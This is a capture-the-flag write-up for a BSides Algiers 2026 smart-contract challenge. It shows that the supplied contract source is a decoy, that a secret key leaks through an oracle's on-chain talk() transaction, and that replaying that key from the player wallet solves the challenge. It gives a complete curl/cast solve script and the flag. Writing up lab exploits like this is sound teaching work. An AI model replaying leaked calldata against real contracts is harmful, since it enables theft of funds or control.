---
title: "The BSides Secret"
ctf: "BSides Algiers 2026"
date: 2026-12-17
category: pwn
difficulty: medium
points: 500
flag_format: "shellmates{...}"
author: "0xkryvon"
---

# The BSides Secret

## Summary

A Next.js front-end wraps a proof-of-work gate (redpwnpow) and then launches a
private EVM chain. The provided `BSidesSecret.sol` source is a decoy: its
"legacy ABI / archived" notes and its `keccak256(abi.encode(key ^ encryptedFlag)) == hashedFlag`
check do not match the deployed runtime bytecode.

The real secret key is hidden in the chain itself. Right after deployment, an
oracle account sends a `talk(bytes32)` transaction to the target contract, and
the emitted `Voice(5)` event shows that the key passes the contract's check. The
key differs per instance (observed: `0x18c`, `0xe772`, `0x6d3b`, `0x90d0`).
Replaying that key from the player wallet sets the target's `solver` slot to the
player, which makes `Setup.isSolved()` return `true` and releases the flag.

## Solution

### Step 1: solve the PoW and launch the instance

Get a challenge from `GET /challenge`, solve it with `redpwnpow`, submit it to
`POST /solution`, then `POST /launch`. `GET /data` then returns the RPC URL, the
player private key, the wallet address and the Setup contract address.

### Step 2: find the oracle's key on-chain

Read the target address via `cast call <Setup> "TARGET()(address)"`. Scan the
latest block's transactions for one sent to the target whose input starts with
`0x52eab0fa` (the `talk(bytes32)` selector). The key is the low bytes of the
32-byte calldata argument.

### Step 3: replay the key from the player wallet

Send `talk(bytes32)` with that key, signed by the player key. The contract's
success branch sets `solver = msg.sender`, so `solver == WALLET` and
`Setup.isSolved() == true`. Then `GET /flag` returns the flag.

### Full solve script

Prerequisites: `curl`, `python3`, foundry `cast`, and the `redpwnpow` binary.

```bash
#!/bin/bash
set -e
BASE="https://blockchain-bsides-secret.challenges.bsides.shellmates.club"
ORIGIN="https://blockchain-bsides-secret.challenges.bsides.shellmates.club"
JAR=/tmp/opencode/bsides-jar.txt
REDPWN=/tmp/opencode/redpwnpow
rm -f "$JAR"

# 1. PoW gate
CH=$(curl -sS -c "$JAR" "$BASE/challenge")
CHAL=$(echo "$CH" | python3 -c 'import json,sys;print(json.load(sys.stdin)["challenge"])')
SOL=$( "$REDPWN" "$CHAL")
curl -sS -b "$JAR" -c "$JAR" -X POST -H "Content-Type: application/json" \
  -d "{\"solution\":\"$SOL\"}" "$BASE/solution" > /dev/null
echo "[pow] PoW solved"

# 2. Launch instance
curl -sS -b "$JAR" -c "$JAR" -X POST "$BASE/launch" > /dev/null
DATA=""
for i in $(seq 1 20); do
  DATA=$(curl -sS -b "$JAR" -c "$JAR" "$BASE/data")
  echo "$DATA" | grep -q '"0"' && break
  sleep 1
done
RPC=$(echo "$DATA" | python3 -c 'import json,sys;d=json.load(sys.stdin);print(d["0"]["RPC_URL"].replace("{ORIGIN}","'"$ORIGIN"'"))')
PRIVKEY=$(echo "$DATA" | python3 -c 'import json,sys;print(json.load(sys.stdin)["1"]["PRIVKEY"])')
WALLET=$(echo "$DATA" | python3 -c 'import json,sys;print(json.load(sys.stdin)["3"]["WALLET_ADDR"])')
SETUP=$(echo "$DATA" | python3 -c 'import json,sys;print(json.load(sys.stdin)["2"]["SETUP_CONTRACT_ADDR"])')
TGT=$(cast call "$SETUP" "TARGET()(address)" --rpc-url "$RPC")
echo "[launch] TARGET=$TGT"

# 3. Find the oracle's talk() key from chain txs
python3 - "$RPC" "$TGT" <<'PY'
import json, sys, urllib.request
rpc, tgt = sys.argv[1], sys.argv[2]
def rpc_call(method, params):
    req = urllib.request.Request(rpc, data=json.dumps(
        {"jsonrpc":"2.0","id":1,"method":method,"params":params}).encode(),
        headers={"Content-Type":"application/json"})
    return json.load(urllib.request.urlopen(req))["result"]
blk = rpc_call("eth_getBlockByNumber", ["latest", True])
key = None
for tx in blk["transactions"]:
    inp = tx.get("input", "")
    if tx.get("to", "").lower() == tgt.lower() and inp.startswith("0x52eab0fa"):
        key = int(inp[-4:], 16)
        break
assert key is not None, "oracle talk() tx not found"
print(f"[oracle] talk key = 0x{key:x}")
open("/tmp/opencode/oracle_key.txt","w").write("%x" % key)
PY
KEY=$(cat /tmp/opencode/oracle_key.txt)

# 4. Replay the key from the player wallet
CAL="0x52eab0fa$(python3 -c "print((0x$KEY).to_bytes(32,'big').hex())")"
cast send "$TGT" --data "$CAL" --private-key "$PRIVKEY" --rpc-url "$RPC" > /tmp/opencode/send.txt || true
sleep 1
echo -n "[solver] "
cast call "$TGT" "solver()(address)" --rpc-url "$RPC"
echo -n "[isSolved] "
cast call "$SETUP" "isSolved()(bool)" --rpc-url "$RPC"
echo "expected solver: $WALLET"

# 5. Flag
echo -n "[flag] "
curl -sS -b "$JAR" -c "$JAR" "$BASE/flag"
echo
```

## Flag

```
shellmates{s3CR3Ts_4re_noT_oNCH4IN}
```
